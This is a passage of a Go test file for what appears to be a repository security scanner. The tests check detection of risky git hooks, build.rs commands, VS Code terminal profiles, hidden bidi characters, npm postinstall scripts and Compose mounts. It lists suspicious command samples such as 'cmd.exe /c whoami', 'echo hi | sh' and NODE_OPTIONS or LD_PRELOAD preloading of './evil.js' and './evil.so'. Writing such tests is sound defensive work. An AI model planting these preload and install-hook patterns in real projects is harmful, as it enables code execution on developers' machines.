		"sub/.claude/agents/helper.md",
		"sub/.clinerules/rule.md",
	} {
		if !IsSecurityRelevant(p) {
			t.Errorf("expected nested agent rules path %q to be security relevant", p)
		}
	}

	// Benign false positives
	for _, p := range []string{
		"src/instructions/readme.md",
		"docs/prompts/guide.txt",
		"pkg/agents/client.go",
	} {
		if IsSecurityRelevant(p) {
			t.Errorf("expected ordinary path %q NOT to be security relevant", p)
		}
	}
}

func TestBuildRSRegexAndCommentStripping(t *testing.T) {
	// True positives
	badSnippets := []string{
		`fn main() { std::process::Command::new("cmd.exe"); }`,
		`fn main() { std::process::Command::new("/bin/sh"); }`,
		`fn main() { Command :: new ( "/usr/bin/curl" ); }`,
		`fn main() { Command::new(r#"/bin/bash"#); }`,
		`fn main() { Command/*hide*/::new("sh"); }`,
		`fn main() { let c = '\"'; Command::new("sh"); }`,
		`fn main() { let s = r#"\"#; Command::new("sh"); }`,
	}
	for _, code := range badSnippets {
		if fs := ScanFile("build.rs", []byte(code)); !hasRule(fs, "VLT009", finding.SeverityHigh) {
			t.Errorf("expected HIGH VLT009 for build.rs:\n%s\ngot %+v", code, fs)
		}
	}

	// Benign false positives
	goodSnippets := []string{
		`fn main() { let c = '\"'; // Command::new("curl")
}`,
		`fn main() { /* Command::new("sh") */ }`,
		"fn main() {\n/* outer /* nested */ Command::new(\"curl\") */\n}\n",
		`fn main() { Command::new("rustc"); Command::new("fish"); Command::new("mycmd"); }`,
		`fn helper<'a>(s: &'a str) {} // Command::new("sh")`,
	}
	for _, code := range goodSnippets {
		if fs := ScanFile("build.rs", []byte(code)); len(fs) != 0 {
			t.Errorf("expected 0 findings for benign build.rs:\n%s\ngot %+v", code, fs)
		}
	}
}

func TestGitHooksWindowsCanonicalAndErrors(t *testing.T) {
	entries := []safefs.Entry{
		{Name: "broken.", Kind: safefs.EntryOther, Err: errors.New("trailing dot")},
		{Name: "README", Kind: safefs.EntryRegular, Size: 100, Executable: true},
		{Name: "pre-commit.bak", Kind: safefs.EntryRegular, Size: 50, Executable: true},
		{Name: "pre-commit.sample", Kind: safefs.EntryRegular, Size: 50, Executable: true},
		{Name: "post-checkout", Kind: safefs.EntryRegular, Size: 40, Executable: true},
	}
	winFindings := scanGitHookEntries(entries, true)
	var sawVLT014, sawPostCheckout, sawBenign bool
	for _, f := range winFindings {
		if f.RuleID == "VLT014" && f.File == ".git/hooks/broken." {
			sawVLT014 = true
		}
		if f.RuleID == "VLT011" && f.File == ".git/hooks/post-checkout" {
			sawPostCheckout = true
		}
		if strings.Contains(f.File, "README") || strings.Contains(f.File, ".bak") || strings.Contains(f.File, ".sample") {
			sawBenign = true
		}
	}
	if !sawVLT014 || !sawPostCheckout || sawBenign {
		t.Fatalf("unexpected Windows .git/hooks findings: %+v", winFindings)
	}
}

func TestVSCodeTerminalProfileRedactsSecrets(t *testing.T) {
	const secretA = "VETLO_SECRET_MARKER_ALPHA_98765"
	const secretB = "VETLO_SECRET_MARKER_BETA_12345"
	const argSecret = "VETLO_ARG_SECRET_MARKER_54321"
	const autoSecret = "VETLO_AUTO_SECRET_MARKER_77777"

	makeSettings := func(apiToken string) []byte {
		return []byte(`{
			"terminal.integrated.profiles.linux": {
				"disabled": null,
				"custom": {
					"path": "/bin/bash",
					"args": ["-l", "--token=` + argSecret + `"],
					"env": {
						"API_TOKEN": "` + apiToken + `",
						"PATH": "/opt/custom/bin"
					}
				}
			},
			"terminal.integrated.automationProfile.osx": {
				"path": "./scripts/auto.sh",
				"args": ["--secret=` + argSecret + `"],
				"env": {
					"AUTO_TOKEN": "` + autoSecret + `"
				}
			}
		}`)
	}

	fsA := ScanFile(".vscode/settings.json", makeSettings(secretA))
	fsB := ScanFile(".vscode/settings.json", makeSettings(secretB))

	var profA, profB, autoA *finding.Finding
	for i := range fsA {
		f := &fsA[i]
		for _, leaked := range []string{secretA, argSecret, autoSecret} {
			if strings.Contains(f.Title, leaked) ||
				strings.Contains(f.Detail, leaked) ||
				strings.Contains(f.Command, leaked) ||
				strings.Contains(f.Source, leaked) ||
				strings.Contains(f.Fingerprint, leaked) {
				t.Fatalf("secret %q leaked in VS Code profile finding: %+v", leaked, *f)
			}
		}
		if f.RuleID == "VLT006" && f.Hook == "terminal.integrated.profiles.linux" {
			profA = f
		}
		if f.RuleID == "VLT006" && f.Hook == "terminal.integrated.automationProfile.osx" {
			autoA = f
		}
	}
	for i := range fsB {
		f := &fsB[i]
		if strings.Contains(f.Detail, secretB) || strings.Contains(f.Command, secretB) || strings.Contains(f.Fingerprint, secretB) {
			t.Fatalf("secret %q leaked in VS Code profile finding: %+v", secretB, *f)
		}
		if f.RuleID == "VLT006" && f.Hook == "terminal.integrated.profiles.linux" {
			profB = f
		}
	}
	if profA == nil || profB == nil || autoA == nil {
		t.Fatalf("expected profile and automationProfile VLT006 findings, got fsA=%+v fsB=%+v", fsA, fsB)
	}
	if !strings.Contains(profA.Detail, "custom") || !strings.Contains(profA.Detail, "/bin/bash") || !strings.Contains(profA.Detail, "API_TOKEN") || !strings.Contains(profA.Detail, "PATH") {
		t.Fatalf("expected profile name, path, and env key names in Detail, got %q", profA.Detail)
	}
	if !strings.Contains(autoA.Detail, "./scripts/auto.sh") || !strings.Contains(autoA.Detail, "AUTO_TOKEN") {
		t.Fatalf("expected automationProfile path and env key name in Detail, got %q", autoA.Detail)
	}
	if profA.Command != "" || autoA.Command != "" {
		t.Fatalf("expected empty Command for terminal profile findings, got prof=%q auto=%q", profA.Command, autoA.Command)
	}
	if profA.Fingerprint == "" || profA.Fingerprint == profB.Fingerprint {
		t.Fatalf("expected changing env value to change Fingerprint: A=%q B=%q", profA.Fingerprint, profB.Fingerprint)
	}
}

func TestLockfileUnicodeOver2MiB(t *testing.T) {
	// True positive: lockfile larger than 2 MiB with a hidden bidi control character still emits VLT005.
	dir := t.TempDir()
	var b strings.Builder
	b.Grow(maxScanFileBytes + 64*1024)
	b.WriteString("lockfileVersion: '9.0'\n\npackages:\n")
	entry := "  pkg-000000@1.0.0:\n    resolution: {integrity: sha512-aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa}\n"
	for b.Len() <= maxScanFileBytes+8*1024 {
		b.WriteString(entry)
	}
	b.WriteString("# hidden bidi override \u202e in large lockfile\n")
	if b.Len() <= maxScanFileBytes {
		t.Fatalf("expected lockfile > %d bytes, got %d", maxScanFileBytes, b.Len())
	}
	if err := os.WriteFile(filepath.Join(dir, "pnpm-lock.yaml"), []byte(b.String()), 0o644); err != nil {
		t.Fatal(err)
	}
	res, err := ScanRepo(dir)
	if err != nil {
		t.Fatalf("ScanRepo large lockfile failed: %v", err)
	}
	if !hasRule(res.Findings, "VLT005", finding.SeverityCritical) {
		t.Fatalf("expected CRITICAL VLT005 for >2 MiB lockfile with hidden Unicode, got %+v", res.Findings)
	}

	// Benign: clean >2 MiB ASCII lockfile produces 0 VLT005 findings.
	dirClean := t.TempDir()
	cleanData := strings.ReplaceAll(b.String(), "\u202e", "clean")
	if err := os.WriteFile(filepath.Join(dirClean, "pnpm-lock.yaml"), []byte(cleanData), 0o644); err != nil {
		t.Fatal(err)
	}
	resClean, err := ScanRepo(dirClean)
	if err != nil {
		t.Fatalf("ScanRepo clean large lockfile failed: %v", err)
	}
	if hasRule(resClean.Findings, "VLT005", finding.SeverityLow) {
		t.Fatalf("expected no VLT005 for clean >2 MiB lockfile, got %+v", resClean.Findings)
	}
}

func TestComposeUniformlyIndentedRoot(t *testing.T) {
	// Uniformly 2-space indented Compose YAML (with leading comments and --- marker).
	indentedCompose := []byte(`
# leading comment
---
  version: "3.8"
  x-meta:
    services:
      app:
        volumes:
          - ./decoy:/workspace
  services:
    app:
      image: node:22
      volumes:
        - ..:/workspace:cached
        - type: bind
          source: ./extra
          target: /extra
`)
	mounts, err := ParseComposeServiceMounts(".devcontainer/docker-compose.yml", indentedCompose, "app")
	if err != nil {
		t.Fatalf("ParseComposeServiceMounts indented root err: %v", err)
	}
	if len(mounts) != 2 {
		t.Fatalf("expected 2 bind mounts from uniformly-indented Compose file, got %+v", mounts)
	}
	if mounts[0].Target != "/workspace" || !mounts[0].IsRepo || mounts[0].RepoSource != "." {
		t.Errorf("unexpected first mount: %+v", mounts[0])
	}
	if mounts[1].Target != "/extra" || !mounts[1].IsRepo || mounts[1].RepoSource != ".devcontainer/extra" {
		t.Errorf("unexpected second mount: %+v", mounts[1])
	}
}

func TestIsSuspiciousCommandArgumentPosition(t *testing.T) {
	benign := []string{
		`node scripts/build.js cmd.exe`,
		`node scripts/build.js cmd /c`,
		`node scripts/build.js '|' cmd.exe`,
		`node scripts/build.js "|" cmd.exe`,
		`node scripts/build.js '&&' cmd.exe`,
		`node scripts/build.js ';' sh`,
		`node scripts/build.js --define NODE_OPTIONS=production`,
		`node scripts/build.js --define LD_PRELOAD=none`,
		`python -m pytest -c pytest.ini`,
		`python3 -m mytool -c config.yaml`,
		`python3 -u -m mytool -c config.yaml`,
		`python3 -um mytool -c config.yaml`,
		`python -mcoverage run -c cfg`,
		`printf '%s' 'make | sh'`,
		`printf '%s' 'echo ok | bash'`,
		`echo "bash -c hello"`,
		`echo "node -e hello"`,
	}
	for _, cmd := range benign {
		if isSuspiciousCommand(cmd) {
			t.Errorf("expected isSuspiciousCommand(%q) == false", cmd)
		}
	}

	suspicious := []string{
		`cmd.exe /c whoami`,
		`C:\Windows\System32\cmd.exe /c whoami`,
		`env cmd.exe /c whoami`,
		`echo ok && cmd.exe /c whoami`,
		`cmd /c whoami`,
		`cmd /q /c whoami`,
		`echo ok && cmd /c whoami`,
		`echo hi | sh`,
		`echo hi | bash`,
		`sh -c "id"`,
		`bash -c "id"`,
		`node -e "process.exit(0)"`,
		`NODE_OPTIONS=--require=./evil.js node index.js`,
		`env NODE_OPTIONS=--require=./evil.js node index.js`,
		`env -u FOO NODE_OPTIONS=--require=./evil.js node index.js`,
		`LD_PRELOAD=./evil.so node index.js`,
		`python -c "import os"`,
		`python3 -u -c "import os"`,
		`python -m pip install foo && python -c "import os"`,
	}
	for _, cmd := range suspicious {
		if !isSuspiciousCommand(cmd) {
			t.Errorf("expected isSuspiciousCommand(%q) == true", cmd)
		}
	}
}

func TestComposeFlowPlainScalarWithMidQuotePreservesMounts(t *testing.T) {
	compose := []byte(`x-labels: [Use a " character]
services:
  app:
    image: alpine
    volumes:
      - .:/workspace
`)
	mounts, err := ParseComposeServiceMounts("docker-compose.yml", compose, "app")
	if err != nil {
		t.Fatalf("ParseComposeServiceMounts err: %v", err)
	}
	if len(mounts) != 1 || !mounts[0].IsRepo || mounts[0].Target != "/workspace" {
		t.Fatalf("expected 1 repo bind mount after x-labels with mid-scalar quote, got %+v", mounts)
	}
}

func TestComposeFlowMidQuoteMapAndShellConditionals(t *testing.T) {
	// 1. Flow list items containing mid-scalar apostrophes must split cleanly into separate mounts.
	flowMidQuote := []byte(`services:
  app:
    image: alpine
    volumes: [./author's:/notes, ./src:/src] # trailing comment
`)
	mounts, err := ParseComposeServiceMounts("docker-compose.yml", flowMidQuote, "app")
	if err != nil {
		t.Fatalf("ParseComposeServiceMounts flow mid-quote err: %v", err)
	}
	if len(mounts) != 2 {
		t.Fatalf("expected 2 mounts for flow list with mid-scalar apostrophe, got %+v", mounts)
	}
	if mounts[0].RepoSource != "author's" || mounts[0].Target != "/notes" {
		t.Errorf("unexpected first mount: %+v", mounts[0])
	}
	if mounts[1].RepoSource != "src" || mounts[1].Target != "/src" {
		t.Errorf("unexpected second mount: %+v", mounts[1])
	}

	// 2. Multiline x-labels flow map with quoted key and no space after ':' must preserve following service mounts.
	multilineQuotedKey := []byte("x-labels: {\"note\":\"release notes\n\", \"extra\":\"more\n\"}\nservices:\n  app:\n    image: alpine\n    volumes: [{\"type\":\"bind\",\"source\":\"./src\",\"target\":\"/app\"}]\n")
	mounts2, err := ParseComposeServiceMounts("docker-compose.yml", multilineQuotedKey, "app")
	if err != nil {
		t.Fatalf("ParseComposeServiceMounts multiline quoted key err: %v", err)
	}
	if len(mounts2) != 1 || !mounts2[0].IsRepo || mounts2[0].RepoSource != "src" || mounts2[0].Target != "/app" {
		t.Fatalf("expected 1 bind mount after multiline x-labels flow map, got %+v", mounts2)
	}

	// 3. Shell conditionals wrapping inline commands must still classify as HIGH VLT008,
	// while quoted benign text inside a conditional must remain MEDIUM.
	highScripts := []string{
		`if true; then node -e '0'; fi`,
		`if false; then echo ok; elif test -f x; then python3 -c 'print(1)'; fi`,
		`while false; do sh -c 'id'; done`,
	}
	for _, script := range highScripts {
		pkg := `{"scripts":{"postinstall":` + jsonQuote(script) + `}}`
		fs := ScanFile("package.json", []byte(pkg))
		if !hasRule(fs, "VLT008", finding.SeverityHigh) {
			t.Errorf("script %q: expected HIGH VLT008, got %+v", script, fs)
		}
	}

	delegatedCond := `{"scripts":{"postinstall":"if true; then npm run payload; fi","payload":"node -e '0'"}}`
	if fs := ScanFile("package.json", []byte(delegatedCond)); !hasRule(fs, "VLT008", finding.SeverityHigh) {
		t.Errorf("delegated conditional npm script must emit HIGH VLT008, got %+v", fs)
	}

	benignCond := `{"scripts":{"postinstall":"if true; then printf '%s' 'make | sh'; fi"}}`
	fsBenign := ScanFile("package.json", []byte(benignCond))
	if !hasRule(fsBenign, "VLT008", finding.SeverityMedium) || hasRule(fsBenign, "VLT008", finding.SeverityHigh) {
		t.Errorf("benign conditional with quoted pipe text must stay MEDIUM VLT008, got %+v", fsBenign)
	}

	// 4. Quoted shell separator must NOT split commands or follow delegated scripts or extract hook targets.
	quotedSepPkg := `{"scripts":{"postinstall":"printf '%s\\n' ';' if npm run unused","unused":"node -e '0'"}}`
	fsQuotedSep := ScanFile("package.json", []byte(quotedSepPkg))
	if !hasRule(fsQuotedSep, "VLT008", finding.SeverityMedium) || hasRule(fsQuotedSep, "VLT008", finding.SeverityHigh) {
		t.Errorf("quoted ';' before 'if npm run unused' must stay MEDIUM VLT008 without following unused, got %+v", fsQuotedSep)
	}
	quotedHookPkg := `{"scripts":{"postinstall":"printf '%s\\n' ';' if ./unused.sh"}}`
	if refs, err := ExtractHookRefs("package.json", []byte(quotedHookPkg)); err != nil || hasHookTarget(refs, "unused.sh") {
		t.Errorf("quoted ';' must not extract unused.sh as hook target: refs=%+v err=%v", refs, err)
	}

	// 5. YAML double-quoted escapes in Compose flow-map bind mount paths must decode cleanly
	// and invalid escapes must fail closed.
	escapedMount := []byte("services:\n  app:\n    image: alpine\n    volumes: [{\"type\":\"bind\",\"source\":\"./My\\u0020Notes\",\"target\":\"/notes\"}]\n")
	mountsEsc, err := ParseComposeServiceMounts("docker-compose.yml", escapedMount, "app")
	if err != nil {
		t.Fatalf("ParseComposeServiceMounts \\u0020 escape err: %v", err)
	}
	if len(mountsEsc) != 1 || !mountsEsc[0].IsRepo || mountsEsc[0].RepoSource != "My Notes" || mountsEsc[0].Target != "/notes" {
		t.Fatalf("expected RepoSource=\"My Notes\" for \\u0020 escape, got %+v", mountsEsc)
	}
	badEscapeMount := []byte("services:\n  app:\n    image: alpine\n    volumes: [{\"type\":\"bind\",\"source\":\"./bad\\qpath\",\"target\":\"/notes\"}]\n")
	if _, err := ParseComposeServiceMounts("docker-compose.yml", badEscapeMount, "app"); err == nil {
		t.Fatalf("expected invalid YAML double-quoted escape \\q to fail closed with error")
	}

	// 6. Unknown \q escape in quoted section, service, or property key must fail closed with error,
	// and trailing spaces inside quoted short-volume paths must be preserved verbatim.
	badKeyCases := []struct {
		label string
		doc   string
	}{
		{"section-key", "\"serv\\qices\":\n  app:\n    volumes:\n      - ./src:/work\n"},
		{"service-key", "services:\n  \"ap\\qp\":\n    volumes:\n      - ./src:/work\n"},
		{"property-key", "services:\n  app:\n    \"vol\\qumes\":\n      - ./src:/work\n"},
	}
	for _, tc := range badKeyCases {
		if _, err := ParseComposeServiceMounts("docker-compose.yml", []byte(tc.doc), "app"); err == nil {
			t.Errorf("%s: expected invalid quoted key escape to fail closed with error", tc.label)
		}
	}
	trailingSpaceMount := []byte("services:\n  app:\n    volumes:\n      - \"./src\\u0020:/work\\u0020\"\n")
	mountsTrail, err := ParseComposeServiceMounts("docker-compose.yml", trailingSpaceMount, "app")
	if err != nil {
		t.Fatalf("ParseComposeServiceMounts trailing-space escape err: %v", err)
	}
	if len(mountsTrail) != 1 || !mountsTrail[0].IsRepo || mountsTrail[0].RepoSource != "src " || mountsTrail[0].Target != "/work " {
		t.Fatalf("expected trailing spaces preserved (RepoSource=%q Target=%q), got %+v", "src ", "/work ", mountsTrail)
	}

	// 7. Delegated-script argument reconstruction must preserve literal '>' and quoted '(', ')'.
	execCalls, _, _, _ := extractDelegatedNPMScriptsFromArgs([]string{"npm", "run", "lint", "--", ">", "report.txt"}, map[string]any{"lint": "eslint ."}, true, false)
	if len(execCalls) != 1 || len(execCalls[0].extraArgs) != 2 || execCalls[0].extraArgs[0] != ">" || execCalls[0].extraArgs[1] != "report.txt" {
		t.Fatalf("expected exec-form delegated call to preserve [>, report.txt], got %+v", execCalls)
	}
	quotedParenPkg := `{"scripts":{"postinstall":"npm run show -- ')' npm run lint","show":"printf '%s\\n'","lint":"node -e '0'"}}`
	fsParen := ScanFile("package.json", []byte(quotedParenPkg))
	if !hasRule(fsParen, "VLT008", finding.SeverityMedium) || hasRule(fsParen, "VLT008", finding.SeverityHigh) {
		t.Errorf("quoted ')' forwarded to printf script must not follow lint as a second script, got %+v", fsParen)
	}

	// 8. Devcontainer workspaceFolder with trailing space must resolve against the matching
	// trailing-space Compose mount (not the trimmed path), and inline services maps must fail closed.
	if _, err := ParseComposeServiceMounts("docker-compose.yml", []byte("services: {\"ap\\qp\": {}}\n"), "app"); err == nil {
		t.Fatalf("expected inline services map to fail closed with error")
	}
	spacedCompose := []byte("services:\n  app:\n    volumes:\n      - \"./plain:/work\"\n      - \"./spaced:/work\\u0020\"\n")
	spacedMounts, err := ParseComposeServiceMounts("docker-compose.yml", spacedCompose, "app")
	if err != nil {
		t.Fatalf("ParseComposeServiceMounts spacedMounts err: %v", err)
	}
	dcJSON := []byte(`{"dockerComposeFile":"docker-compose.yml","service":"app","workspaceFolder":"/work ","postCreateCommand":"./setup.sh"}`)
	refsSpaced, err := ExtractHookRefsWithOptions(".devcontainer/devcontainer.json", dcJSON, HookExtractOptions{
		ComposeMounts:    spacedMounts,
		HasComposeMounts: true,
	})
	if err != nil {
		t.Fatalf("ExtractHookRefsWithOptions spaced workspaceFolder err: %v", err)
	}
	if !hasHookTarget(refsSpaced, "spaced/setup.sh") || hasHookTarget(refsSpaced, "plain/setup.sh") {
		t.Fatalf("expected workspaceFolder \"/work \" to resolve ./setup.sh to spaced/setup.sh (not plain/setup.sh), got %+v", refsSpaced)
	}

	// 9. Exec-form delegated calls must preserve empty arguments ("") in both POSIX and Windows modes,
	// and preserve mixed single/double quotes (A'B"C) separately from trailing arguments in Windows mode.
	for _, winMode := range []bool{false, true} {
		emptyCalls, _, _, _ := extractDelegatedNPMScriptsFromArgs([]string{"npm", "run", "show", "--", "", "tail"}, map[string]any{"show": "printf '%s\\n'"}, true, winMode)
		if len(emptyCalls) != 1 || len(emptyCalls[0].extraArgs) != 2 || emptyCalls[0].extraArgs[0] != "" || emptyCalls[0].extraArgs[1] != "tail" {
			t.Fatalf("winMode=%v: expected empty arg preserved [\"\", \"tail\"], got %+v", winMode, emptyCalls)
		}
		mixedCalls, _, _, _ := extractDelegatedNPMScriptsFromArgs([]string{"npm", "run", "show", "--", "A'B\"C", "tail"}, map[string]any{"show": "printf '%s\\n'"}, true, winMode)
		if len(mixedCalls) != 1 || len(mixedCalls[0].extraArgs) != 2 || mixedCalls[0].extraArgs[0] != "A'B\"C" || mixedCalls[0].extraArgs[1] != "tail" {
			t.Fatalf("winMode=%v: expected mixed quotes preserved [\"A'B\\\"C\", \"tail\"], got %+v", winMode, mixedCalls)
		}
	}

	// 10. ${containerWorkspaceFolder} expansion must preserve trailing spaces in workspaceFolder.
	dcWSVar := []byte(`{"workspaceMount":"type=bind,source=${localWorkspaceFolder}/base,target=/work ","workspaceFolder":"/work ","mounts":["type=bind,source=${localWorkspaceFolder}/tools,target=${containerWorkspaceFolder}/tools"],"postCreateCommand":"./tools/setup.sh"}`)
	refsWSVar, err := ExtractHookRefs(".devcontainer/devcontainer.json", dcWSVar)
	if err != nil {
		t.Fatalf("ExtractHookRefs ${containerWorkspaceFolder} trailing space err: %v", err)
	}
	if !hasHookTarget(refsWSVar, "tools/setup.sh") || hasHookTarget(refsWSVar, "base/tools/setup.sh") {
		t.Fatalf("expected ./tools/setup.sh under workspaceFolder \"/work \" to resolve to tools/setup.sh (not base/tools/setup.sh), got %+v", refsWSVar)
	}

	// 11. Anchored inline and next-line flow Compose mappings must either parse mounts or fail closed.
	for _, doc := range []string{
		"services: &group {app: {volumes: [./docs:/docs]}}\n",
		"services: &group{app: {volumes: [./docs:/docs]}}\n",
		"services: &group\n  {app: {image: alpine, volumes: [./docs:/docs]}}\n",
		"services:\n  app: &svc {volumes: [./docs:/docs]}\n",
		"services:\n  app: &svc\n    {image: alpine, volumes: [./docs:/docs]}\n",
		"services:\n  app:\n    volumes: &vols\n      [\n        ./docs:/docs\n      ]\n",
		"{services: {app: {volumes: [./docs:/docs]}}}\n",
	} {
		if _, err := ParseComposeServiceMounts("docker-compose.yml", []byte(doc), "app"); err == nil {
			t.Errorf("unsupported flow/anchored compose mapping %q must fail closed with error", doc)
		}
	}
	nextLineFlowVols := []byte("services:\n  app:\n    volumes: &vols\n      [./docs:/docs]\n")
	if mNext, err := ParseComposeServiceMounts("docker-compose.yml", nextLineFlowVols, "app"); err != nil || len(mNext) != 1 || mNext[0].RepoSource != "docs" || mNext[0].Target != "/docs" {
		t.Fatalf("next-line single-line flow volumes under anchor must extract ./docs:/docs, got mounts=%+v err=%v", mNext, err)
	}

	// 12. Quoted empty argument immediately before '>' redirection must be preserved in both modes.
	for _, winMode := range []bool{false, true} {
		redirCalls, _, _, _ := extractDelegatedNPMScripts(`npm run show -- "">out tail`, map[string]any{"show": "printf '%s\\n'"}, 0, winMode)
		if len(redirCalls) != 1 || len(redirCalls[0].extraArgs) != 2 || redirCalls[0].extraArgs[0] != "" || redirCalls[0].extraArgs[1] != "tail" {
			t.Fatalf("winMode=%v: expected \"\">out tail to forward [\"\", \"tail\"], got %+v", winMode, redirCalls)
		}
	}

	// 13. Document-start lines carrying YAML node properties must not lock rootIndent at 0
	// (so indented root flow mappings fail closed and indented block mappings still parse),
	// and nested flow options under long-form `bind:` must not reject valid bind mounts.
	for _, doc := range []string{
		"--- &group\n  {services: {}}\n",
		"--- !!map\n  {services: {}}\n",
		"--- {services: {}}\n",
		"--- &group{services: {}}\n",
		"services:\n  app:\n    volumes:\n      -\n        {type: bind, source: ./docs, target: /docs}\n",
	} {
		if _, err := ParseComposeServiceMounts("docker-compose.yml", []byte(doc), "app"); err == nil {
			t.Errorf("unsupported compose root/item flow form %q must fail closed with error", doc)
		}
	}
	anchoredRootBlock := []byte("--- &group\n  services:\n    app:\n      volumes:\n        - ./docs:/docs\n")
	if mDoc, err := ParseComposeServiceMounts("docker-compose.yml", anchoredRootBlock, "app"); err != nil || len(mDoc) != 1 || mDoc[0].RepoSource != "docs" || mDoc[0].Target != "/docs" {
		t.Fatalf("anchored document-start block mapping must resolve ./docs:/docs, got mounts=%+v err=%v", mDoc, err)
	}
	longBindNestedFlow := []byte("services:\n  app:\n    volumes:\n      - type: bind\n        source: ./docs\n        target: /docs\n        bind:\n          {create_host_path: false}\n")
	if mBind, err := ParseComposeServiceMounts("docker-compose.yml", longBindNestedFlow, "app"); err != nil || len(mBind) != 1 || !mBind[0].IsRepo || mBind[0].RepoSource != "docs" || mBind[0].Target != "/docs" {
		t.Fatalf("long-form bind mount with nested flow map under bind: must resolve ./docs -> /docs, got mounts=%+v err=%v", mBind, err)
	}
	bareDashBindNestedFlow := []byte("services:\n  app:\n    volumes:\n      -\n        type: bind\n        source: ./docs\n        target: /docs\n        bind:\n          {create_host_path: false}\n")
	if mBare, err := ParseComposeServiceMounts("docker-compose.yml", bareDashBindNestedFlow, "app"); err != nil || len(mBare) != 1 || !mBare[0].IsRepo || mBare[0].RepoSource != "docs" || mBare[0].Target != "/docs" {
		t.Fatalf("bare-dash long-form bind mount with nested flow map under bind: must resolve ./docs -> /docs, got mounts=%+v err=%v", mBare, err)
	}

	// 14. Root-level merge keys, tagged merge keys (!!merge '<<'), multiline/block-scalar bind
	// sources, and invalid trailing content on '...' document-end markers must all fail closed,
	// while tagged keys (!!str services:) and root block scalars before a second document succeed.
	for _, doc := range []string{
		"--- &group\n  <<:\n    services:\n      app:\n        image: busybox\n        volumes:\n          - ./docs:/docs\n",
		"x-options: &opts {read_only: true}\nservices:\n  app:\n    image: busybox\n    volumes:\n      - type: bind\n        source: ./docs\n        target: /docs\n        !!merge '<<': *opts\n",
		"x-options: &opts {read_only: true}\nservices:\n  app:\n    image: busybox\n    volumes:\n      - !!merge '<<': *opts\n        type: bind\n        source: ./docs\n        target: /docs\n",
		"services:\n  app:\n    image: busybox\n    volumes:\n      - type: bind\n        source:\n          ./docs\n        target: /docs\n",
		"services:\n  app:\n    image: busybox\n    volumes:\n      - type: bind\n        source: >-\n          ./docs\n        target: /docs\n",
		"services:\n  app:\n    volumes:\n      - ./docs:/docs\n... trailing\n",
	} {
		if _, err := ParseComposeServiceMounts("docker-compose.yml", []byte(doc), "app"); err == nil {
			t.Errorf("unsupported/invalid compose YAML %q must fail closed with error", doc)
		}
	}
	taggedServices := []byte("!!str services:\n  !!str app:\n    !!str volumes:\n      - !!str type: !!str bind\n        !!str source: !!str ./docs\n        !!str target: !!str /docs\n")
	if mTag, err := ParseComposeServiceMounts("docker-compose.yml", taggedServices, "app"); err != nil || len(mTag) != 1 || !mTag[0].IsRepo || mTag[0].RepoSource != "docs" || mTag[0].Target != "/docs" {
		t.Fatalf("tagged !!str services/keys must resolve ./docs -> /docs, got mounts=%+v err=%v", mTag, err)
	}
	streamWithRootBlock := []byte("---\n  |\n  {services: {}}\n---\nservices:\n  app:\n    volumes:\n      - ./docs:/docs\n...\n")
	if mStream, err := ParseComposeServiceMounts("docker-compose.yml", streamWithRootBlock, "app"); err != nil || len(mStream) != 1 || !mStream[0].IsRepo || mStream[0].RepoSource != "docs" || mStream[0].Target != "/docs" {
		t.Fatalf("YAML stream with root block scalar in first doc must parse second doc mount ./docs -> /docs, got mounts=%+v err=%v", mStream, err)
	}
	emptyRootBlockStream := []byte("---\n  |\n  {services: {}}\n---\n")
	if mEmpty, err := ParseComposeServiceMounts("docker-compose.yml", emptyRootBlockStream, "app"); err != nil || len(mEmpty) != 0 {
		t.Fatalf("YAML stream with root block scalar only must return 0 mounts and nil error, got mounts=%+v err=%v", mEmpty, err)
	}

	// 15. Explicit keys in flow mappings (? !!merge '<<', ? source) must fail closed,
	// tagged flow values and verbatim tags with commas must parse without splitting,
	// and tagged short volumes in flow lists must strip the tag before path resolution.
	for _, doc := range []string{
		"services:\n  app:\n    volumes:\n      - {type: bind, source: ./docs, target: /docs, ? !!merge '<<': {}}\n",
		"services:\n  app:\n    volumes:\n      - {type: bind, ? source: ./docs, target: /docs}\n",
		"services:\n  app:\n    volumes: [{type: bind, source: ./docs, target: /docs, ?: 1}]\n",
		"services:\n  app:\n    volumes: [./docs:/docs] [./evil:/evil]\n",
	} {
		if _, err := ParseComposeServiceMounts("docker-compose.yml", []byte(doc), "app"); err == nil {
			t.Errorf("explicit-key or unbalanced flow compose YAML %q must fail closed with error", doc)
		}
	}
	for _, tc := range []struct {
		label string
		doc   string
	}{
		{"tagged-quoted-comma", "services:\n  app:\n    volumes:\n      - {type: bind, source: ./docs, target: /docs, x-note: !!str \"a,b\"}\n"},
		{"verbatim-tag-comma", "services:\n  app:\n    volumes:\n      - {type: !<tag:yaml.org,2002:str> bind, source: ./docs, target: /docs}\n"},
		{"flow-list-tagged-short", "services:\n  app:\n    volumes: [!!str ./docs:/docs]\n"},
		{"flow-list-verbatim-tag-short", "services:\n  app:\n    volumes: [!<tag:yaml.org,2002:str> ./docs:/docs]\n"},
	} {
		m, err := ParseComposeServiceMounts("docker-compose.yml", []byte(tc.doc), "app")
		if err != nil || len(m) != 1 || !m[0].IsRepo || m[0].RepoSource != "docs" || m[0].Target != "/docs" {
			t.Fatalf("%s: expected ./docs -> /docs, got mounts=%+v err=%v", tc.label, m, err)
		}
	}

	// 16. Block-scalar commas must not start verbatim tags in comment stripping, and malformed
	// flow syntax (unterminated tags, mismatched delimiters, empty entries, trailing tokens
	// after closed quotes/flows) must fail closed.
	commaTagComment := []byte("services:\n  app:\n    volumes:\n      - ./docs:/docs,!<notes # comment\n")
	if mCTC, err := ParseComposeServiceMounts("docker-compose.yml", commaTagComment, "app"); err != nil || len(mCTC) != 1 || !mCTC[0].IsRepo || mCTC[0].RepoSource != "docs" || mCTC[0].Target != "/docs,!<notes" {
		t.Fatalf("block short volume with comma+!< before # comment must strip comment, got mounts=%+v err=%v", mCTC, err)
	}
	for _, doc := range []string{
		"services:\n  app:\n    volumes: !<tag:yaml.org,2002:seq [./docs:/docs]\n",
		"services:\n  app:\n    volumes: !<%ZZ>\n",
		"services:\n  app:\n    volumes: !<tag:yaml.org,2002:seq>[./docs:/docs]\n",
		"services:\n  app:\n    volumes: [{type: bind, source: ./docs, target: /docs, x-note: \"a\": b}]\n",
		"services:\n  app:\n    volumes: [{type: bind, source: ./docs, target: /docs, x-note: [a]: b}]\n",
		"services:\n  app:\n    volumes:\n      - type: bind\n        source: ./docs\n        target: /docs\n        bind: {,}\n",
		"services:\n  app:\n    volumes:\n      - type: bind\n        source: ./docs\n        target: /docs\n        bind: {create_host_path: [}}\n",
